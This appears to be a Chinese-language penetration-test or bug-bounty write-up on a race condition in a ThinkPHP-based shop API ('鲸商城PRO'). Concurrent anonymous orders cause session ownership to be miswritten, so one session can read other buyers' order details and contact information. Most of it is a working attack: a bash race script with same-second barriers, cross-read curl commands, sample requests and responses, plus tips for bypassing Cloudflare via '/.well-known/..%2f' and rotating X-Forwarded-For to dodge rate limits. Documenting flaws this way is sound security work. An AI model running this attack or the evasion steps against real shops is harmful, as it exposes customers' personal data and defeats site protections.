# 鲸商城PRO /shopApi 匿名下单并发 → 会话归属错写 → 跨 contact 读同批次订单

## 0. 一句话
同一秒并发用多个「全新、不同 contact」的会话调 `/shopApi/Pay/order`，服务端会把「PHPSESSID ↔ 订单/contact」的归属写串；
随后某会话**不带 `query_password`** 也能用 `/shopApi/Order/info` 读到同批次其它 contact 的订单明细（含联系方式）。
根因是并发状态写竞态，**不是**可无限扩散的 IDOR：串行下单不触发，批次外历史订单读不到。

## 1. 前置
- 目标：鲸商城PRO / 同类 ThinkPHP 8 商城，买家端 `/shopApi/` 可达；
- 零凭据：不需要账号、token、登录态；`PHPSESSID` 由下单响应下发；
- 需要一个在售 `goods_key` 与可用 `channel_id`（示例 `goods_key=eqknjy`、`channel_id=7`、`quantity=2`）；
- 目标若在 Cloudflare 后：`curl --noproxy '*'` 直连源站（requests 的 TLS 指纹常被 CF 403），
  或用 `/.well-known/..%2f` 前缀旁路；正常请求间隔 ≥3.5s 以避免 CF 1015（并发批次本身只有 2~3 发，不影响）；
- 每个会话必须**全新无 Cookie**；下单频控按 `X-Forwarded-For` 计数，逐单换 XFF。

## 2. 并发下单（同一秒屏障）

```bash
# 用法: ./race.sh https://TARGET eqknjy 7 2
HOST=${1:-https://TARGET}
GOODS=${2:-eqknjy}
CHANNEL=${3:-7}
QTY=${4:-2}
WORK=$(mktemp -d); echo "workdir=$WORK"
TS=$(date +%H%M%S)

create() {  # $1=tag  $2=xff
  curl -s --noproxy '*' -c "$WORK/jar_$1.txt" -D "$WORK/hdr_$1.txt" \
    -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
    -H "X-Forwarded-For: $2" \
    -X POST "$HOST/shopApi/Pay/order" \
    -d "{\"goods_key\":\"$GOODS\",\"quantity\":$QTY,\"channel_id\":$CHANNEL,\"contact\":\"probe$1$TS@example.com\",\"query_password\":\"\",\"extend\":{}}" \
    -o "$WORK/order_$1.json"
}

# 同秒屏障：等到下一个整秒的前 ~120ms 再一起放行
wait_next_second() {
  python3 - <<'EOF'
import time
t = time.time(); nxt = int(t) + 1
while time.time() < nxt - 0.12: time.sleep(0.002)
EOF
}

wait_next_second
create F 198.51.100.31 & create G 198.51.100.32 & create H 198.51.100.33 &
wait

# 取每单 trade_no
for t in F G H; do
  echo "== $t"; cat "$WORK/order_$t.json"; echo
  grep -i '^set-cookie' "$WORK/hdr_$t.txt"
done
```

判「竞态触发」的关键：三单的创建时间落在同一 UNIX 秒。

## 3. 交叉读取（关键：不带 query_password）

```bash
# 用 F 的 jar 去读 G 的订单号
GT=$(python3 -c 'import json,sys;print(json.load(open(sys.argv[1]))["data"]["trade_no"])' $WORK/order_G.json)
curl -s --noproxy '*' -b "$WORK/jar_F.txt" -w '\n[%{http_code} %{size_download}B]\n' \
  -H 'Content-Type: application/json' \
  -X POST "$HOST/shopApi/Order/info" \
  -d "{\"trade_no\":\"$GT\",\"dump\":1}"

# 反向：用 G 的 jar 读 F 的订单
FT=$(python3 -c 'import json,sys;print(json.load(open(sys.argv[1]))["data"]["trade_no"])' $WORK/order_F.json)
curl -s --noproxy '*' -b "$WORK/jar_G.txt" -w '\n[%{http_code} %{size_download}B]\n' \
  -H 'Content-Type: application/json' \
  -X POST "$HOST/shopApi/Order/info" \
  -d "{\"trade_no\":\"$FT\",\"dump\":1}"
```

原始报文形态（实测回显，脱敏）：

```http
POST /shopApi/Pay/order HTTP/1.1
Host: <TARGET>
Content-Type: application/json
X-Requested-With: XMLHttpRequest
X-Forwarded-For: 198.51.100.31

{"goods_key":"eqknjy","quantity":2,"channel_id":7,"contact":"probeF@example.com","query_password":"","extend":{}}
```
→ `HTTP 200 {"code":1,"msg":"success","data":{"trade_no":"JR...BWER6K","total_amount":6.1,...}}`
   `Set-Cookie: PHPSESSID=<A>`

```http
POST /shopApi/Pay/order HTTP/1.1
Host: <TARGET>
Content-Type: application/json
X-Forwarded-For: 198.51.100.32

{"goods_key":"eqknjy","quantity":2,"channel_id":7,"contact":"probeG@example.com","query_password":"","extend":{}}
```
→ `HTTP 200 {"code":1,"msg":"success","data":{"trade_no":"JR...H2BKB1",...}}`
   `Set-Cookie: PHPSESSID=<B>`

```http
POST /shopApi/Order/info HTTP/1.1
Host: <TARGET>
Content-Type: application/json
Cookie: PHPSESSID=<A>

{"trade_no":"JR...H2BKB1","dump":1}
```
→ `HTTP 200 836B {"code":1,"msg":"success","data":{"trade_no":"JR...H2BKB1","contact":"probeG@example.com","status":0,...}}`
   —— 会话 A 用的是 probeF 的 contact，却读到 probeG 的订单，且**全程没有 `query_password` 字段**。

## 4. 判据汇总
| 现象 | 含义 |
|---|---|
| 200 / 约 700~900B / `code=1` 且 `data.contact` ≠ 本会话下单 contact | **命中**：归属错写，跨 contact 读成功 |
| 200 / 约 91B / `{"code":0,"msg":"请使用联系方式重新查询后操作"}` | 未命中：串行组、批次外订单、被拒会话的常态 |
| 200 / 约 63B / `code=0` 同上消息 | 同批次内被"反向剥夺"的会话，连自己单都读不到，仍是同一竞态表现 |

## 5. 阴性 / 边界对照（判"是不是普通 IDOR"必做）
- **串行对照**：严格间隔 3s 下单一组，交叉读 40 次 → 全部 91B `code=0`。说明并发是必要条件。
- **批次外对照**：拿命中会话去读历史已付款订单（如 `JR...DL7C8G`）→ 91B `code=0`。说明读权只在同批次内泄漏。
- **持久性**：命中后 ≥5 分钟，仅带 `PHPSESSID` 头（不带其它任何东西）复测仍 `code=1` → 错权挂在服务端 session 上。
- 结论表述务必写成「并发竞态导致同批次归属错写」，**不要**写成「无关键话可读任意订单」。

## 6. 常见失败原因
1. 并发没真正同秒：顺序 curl 或线程启动抖动过大 → 需要共同起跑屏障（barrier / 等到下一整秒）。
2. 会话不是全新的：复用了带旧归属的 Cookie。
3. 走代理 / TLS 被 CF 拦：加 `--noproxy '*'`，或用 `/.well-known/..%2f` 前缀旁路。
4. 下单被限：同出口连发多单，未逐单换 `X-Forwarded-For`。
5. 命中不稳定：实测批次 1 双向命中，批次 2 是单向（一个会话读通 3 单、另两个被剥夺）。多跑 2~3 个批次。

## 7. 现实影响与注意
只有当站内真实买家的下单与攻击者批次落在同一秒时，其订单才有概率被错绑到攻击者会话而被读取（明细 + 联系方式）。
本轮未与真实买家同秒验证，故定级 medium。取证明用自有 probe contact，避免在业务高峰批量跑。